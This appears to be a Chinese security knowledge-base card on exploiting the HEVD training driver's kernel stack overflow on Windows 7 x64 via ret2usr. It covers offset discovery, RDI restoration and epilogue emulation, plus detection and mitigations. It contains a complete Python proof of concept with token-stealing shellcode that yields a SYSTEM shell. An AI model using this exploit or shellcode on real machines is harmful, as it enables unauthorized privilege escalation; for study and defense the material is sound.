---
id: binary-pwn-kernel-hevd-win7-x64-stack-overflow-ret2usr-return-restore
title: Win7 x64 内核栈溢出 ret2usr 完整提权：ret 劫持到用户态 shellcode 后恢复被覆盖的 RDI 并模拟 add rsp,0x28; ret 返回内核调用链
type: scenario
domain: binary
path: binary/pwn/kernel
technique: windows-kernel-stack-overflow-ret2usr-return-path-restore
tags:
- windows
- kernel
- pwn
- stack-overflow
- ret2usr
- hevd
- shellcode
- token-stealing
- register-restore
- lpe
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1002
  verified_at: '2026-11-22T02:07:20+08:00'
  notes: 已对照原文与 8 张图核对：IOCTL 0x222003、偏移 2056=A*2048+B*8+addr、NOP 后于 IrpDeviceIoCtlHandler+0x330 and [rdi+38h] 崩溃（rdi=0x4242）、rdi=rbx-0xd0 恢复、add rsp,0x28;ret 尾声、Win7 token 偏移 0x70/0x180/0x188/0x208 与 shellcode 字节逐一吻合，截图 08 whoami=nt authority\system；原文为训练驱动未声明版本区间故未设 affected_versions；PoC 未执行
url: /docs/binary/pwn/kernel/binary-pwn-kernel-hevd-win7-x64-stack-overflow-ret2usr-return-restore/
draft: false
kb_aliases:
- HEVD 栈溢出 Win7 x64
- ret2usr 内核
- 内核 shellcode 返回调用者
- add rsp,0x28 恢复
- RDI 寄存器恢复
- StackOverflowIoctlHandler
- IrpDeviceIoCtlHandler 崩溃恢复
---

## 一句话结论

Win7 x64 无 SMEP，HEVD 的 `TriggerStackOverflow` 用未校验长度的 `memmove` 覆盖内核栈返回地址后，可把 `ret` 直接指向用户态 `VirtualAlloc` 的 RWX shellcode（ret2usr）；但溢出填充同时破坏了被调用者保存寄存器（本例 RDI），shellcode 必须在结尾恢复 RDI（`mov rdi,rbx; sub rdi,0xd0`）并模拟被劫持函数的尾声 `add rsp,0x28; ret`，才能让控制流无崩溃地回到 `IrpDeviceIoCtlHandler`，再用 EPROCESS 遍历窃取 System Token 完成提权。

## 原理

- **入口与偏移**：向设备 `\\.\HackSysExtremeVulnerableDriver` 发送 IOCTL `0x222003` 进入 `TriggerStackOverflow`；函数把用户缓冲区 `memmove` 进 2048 字节栈数组且不校验长度。本构建中偏移 2056 = 2048（填满数组）+ 8（填充字节，覆盖到返回地址前的保存区）处为返回地址，payload 为 `A*2048 + B*8 + <8 字节目标地址>`。
- **ret2usr 为什么可用**：Win7 x64 默认没有 SMEP，Ring0 可以执行用户页；`VirtualAlloc(..., 0x3000, 0x40)`（PAGE_EXECUTE_READWRITE）分配的仓库地址填入返回地址即可在驱动 `ret` 时跳入用户 shellcode（SMEP 系统上该步会触发 0xFC 蓝屏，见关联卡）。
- **先验证"只跳 shellcode 还不够"**：把 shellcode 设为 100 个 NOP，控制流能进入 shellcode，但继续执行后在内核 `IrpDeviceIoCtlHandler+0x330` 的 `and qword ptr [rdi+38h], 0` 处崩溃（0x3b/0x3d，`rdi=0x4242424242424242`）——溢出用 `B` 覆盖了 callee-saved 的 RDI，调用者后续仍按原值使用它。
- **恢复 RDI 的推导**：回到"不溢出"的发送长度，在 `TriggerStackOverflow` 的 `ret` 处断下 dump 寄存器，得到本构建 `rbx=fffffa80062e06a0`、`rdi=fffffa80062e05d0`，两者固定关系 `rdi = rbx - 0xd0`；因此 shellcode 结尾用 `mov rdi,rbx; sub rdi,0xd0` 还原 RDI（RBX 未被本次溢出破坏，可直接作锚点）。
- **模拟函数尾声**：正常路径 `TriggerStackOverflow` 返回后进入 `StackOverflowIoctlHandler+0x1a` 执行 `add rsp, 0x28; ret` 再到 `IrpDeviceIoCtlHandler`。劫持后这段尾声被跳过，shellcode 必须自行执行 `add rsp,0x28; ret`，否则栈指针错位、返回地址取错。
- **组合后的完整 stub**：`add rsp,0x28; mov rdi,rbx; sub rdi,0xd0; ret`。`add rsp` 先按原函数尾声调整栈，再恢复 RDI，最后 `ret` 弹出 `IrpDeviceIoCtlHandler` 的返回地址继续正常执行；原文实测该 stub 运行后内核不再崩溃。
- **Token 窃取收尾（Win7 偏移）**：shellcode 先 push 保存用到的寄存器（`push rax/rcx/r11/rdx`），`gs:[0x188]` 取 KTHREAD，`[KTHREAD+0x70]`（ApcState.Process）取当前 EPROCESS；循环沿 `ActiveProcessLinks +0x188` 遍历，比较 `UniqueProcessId +0x180 == 4` 找到 System；读取 `System.EPROCESS+0x208`（Token），按低 3 位引用计数标志合并后写回当前进程 `+0x208`；随后 pop 还原寄存器进入 stub 返回。偏移随 Windows build 变化，Win10 的对应偏移不同（见关联卡）。
- **为什么能稳定提权**：只替换 `EPROCESS.Token` 指针、保留引用计数低位，当前进程及其后续子进程即获得 System 令牌；原文最终脚本 `Popen("start cmd")` 后 `whoami` 为 `nt authority\system`。

## 触发条件

- Windows 7 x64（或其它未启用 SMEP 的 x64 内核）靶机；Win8+ 默认 SMEP 时需先绕过。
- 存在把用户可控长度直接 memmove/memcpy 进固定内核栈缓冲区的驱动，且设备对象 ACL 允许普通用户打开并发送 IOCTL（HEVD 默认满足）。
- 能确定目标构建的返回地址偏移（本例 2056/0x808，依赖编译器与栈帧，不能跨驱动照搬）。
- 有双机调试条件用于确认寄存器关系（或已知同构建的 RDI/RBX 偏移关系）。
- 目标 classpath 无关；shellcode 偏移需与目标 Windows build 的 EPROCESS 布局匹配（本例 Win7 SP1 x64：+0x70/+0x180/+0x188/+0x208）。

## 利用步骤

1. `CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver", 0xC0000000, 0, None, 0x3, 0, None)` 获取设备句柄。
2. 用 `"A"*3000` 触发蓝屏并在 WinDbg 中确认 `TriggerStackOverflow+0xc8` 的 `ret` 与栈上 `0x4141...`，定位返回地址；逐步缩小到 `A*2048 + B*8 + addr`（偏移 2056）。
3. 在非溢出状态下断在 `ret` 处 dump 寄存器，得到本构建 `rdi = rbx - 0xd0` 等恢复关系。
4. `VirtualAlloc` 分配 RWX 缓冲区，写入 token 窃取 shellcode + 恢复 stub，`memmove` 拷贝并用 `struct.pack("<Q", addr)` 生成 8 字节地址。
5. 发送 `DeviceIoControl(hevd, 0x222003, buf, len(buf)-1, ...)`（`create_string_buffer` 会多一个 NUL，长度减 1）。
6. 驱动 `ret` 跳入用户 shellcode；shellcode 完成 token 替换后 `add rsp,0x28; mov rdi,rbx; sub rdi,0xd0; ret` 回到内核调用链，用户态继续执行并 `Popen("start cmd")`，新 cmd 为 `nt authority\system`。

## PoC

```python
# 原文完整利用核心（Win7 x64，HEVD 2.0；未在本机执行）
import ctypes, struct
from ctypes import *

kernel32 = windll.kernel32
hevd = kernel32.CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver",
                            0xC0000000, 0, None, 0x3, 0, None)

shellcode1 = (
"\x50\x51\x41\x53\x52\x48\x31\xC0\x65\x48\x8B\x80\x88\x01\x00\x00"  # push regs; rax=gs:[0x188]
"\x48\x8B\x40\x70\x48\x89\xC1\x49\x89\xCB\x49\x83\xE3\x07\xBA\x04"  # rax=[rax+0x70]; rcx=cur; r11=token&7; rdx=4
"\x00\x00\x00\x48\x8B\x80\x88\x01\x00\x00\x48\x2D\x88\x01\x00\x00"  # rax=[rax+0x188]; rax-=0x188
"\x48\x39\x90\x80\x01\x00\x00\x75\xEA\x48\x8B\x90\x08\x02\x00\x00"  # cmp [rax+0x180],4; jne; rdx=[rax+0x208]
"\x48\x83\xE2\xF0\x4C\x09\xDA\x48\x89\x91\x08\x02\x00\x00\x5A\x41"  # and rdx,~0xF; or rdx,r11; [rcx+0x208]=rdx
"\x5B\x59\x58"
)
restoration_stub = (
"\x48\x83\xc4\x28"               # add rsp,0x28
"\x48\x89\xDF"                   # mov rdi,rbx
"\x48\x81\xEF\xD0\x00\x00\x00"   # sub rdi,0xd0
"\xc3"                           # ret
)
shellcode = shellcode1 + restoration_stub
addr = kernel32.VirtualAlloc(c_int64(0), c_int(len(shellcode)), c_int(0x3000), c_int(0x40))
memmove(addr, shellcode, len(shellcode))
addr = struct.pack("<Q", addr)
buf = create_string_buffer("A"*2048 + "B"*8 + addr)
kernel32.DeviceIoControl(hevd, 0x222003, addressof(buf), len(buf)-1, None, 0, byref(c_ulong()), None)
Popen("start cmd", shell=True)   # 新 shell 为 nt authority\system
```

## 变体与关联

- 原语与偏移不同的同族卡：[[binary-pwn-kernel-windows-driver-stack-overflow-ioctl-ret-hijack]]（另一构建返回地址 0x818，且明确停于 Win8+ SMEP 蓝屏），本卡补上 Win7 x64 ret2usr 成功路径与"返回调用者"的寄存器/栈恢复细节。
- SMEP 开启时的替代路径：[[binary-pwn-kernel-windows-smep-bypass-cr4-rop]]；shellcode 返回用户态的另一种干净收尾：[[binary-pwn-kernel-windows-kernel-shellcode-return-trapframe-swapgs-sysret]]（TrapFrame + swapgs/sysret，适用于栈无法简单恢复的多段 ROP）。
- Token 窃取通用原理与 Win10 偏移：[[binary-pwn-kernel-windows-shellcode-token-steal-eprocess]]。
- 变体：被劫持函数尾声不是 `add rsp,0x28` 时需按其反汇编替换；寄存器恢复锚点也可换成其它未被溢出破坏的寄存器；不恢复寄存器直接 `swapgs;sysret`/TrapFrame 返回可绕过对调用者状态的依赖。
- 边界：Win8+ SMEP/SMAP、KVA Shadow、HVCI 会使 ret2usr 失效；EPROCESS 偏移跨 build 变化；`/GS` 栈 cookie、CFG/CET 会拦截返回地址覆盖与间接跳转。

## 检测与防御

- 驱动侧：拷贝前做 `min(Size, sizeof(buf))` 校验与 `ProbeForWrite`；启用 `/GS`、`/guard:cf`、CET；生产驱动开 Driver Verifier。
- 系统侧：保持 SMEP/SMAP、HVCI、KASLR 开启；Win7 等无 SMEP 系统应限制驱动加载与设备 ACL。
- 检测：普通进程向驱动发送超长 IOCTL 后内核崩溃转储中 `RetAddr` 落在用户地址空间；`and qword ptr [rdi+38h]` 类异常与 `rdi=0x4141/0x4242` 填充特征；EPROCESS.Token 突变为 System 令牌且进程镜像非系统进程；`gs:[0x188]`+`0x180/0x188/0x208` 常量序列与 `add rsp,0x28; ret` stub 的 shellcode 特征。
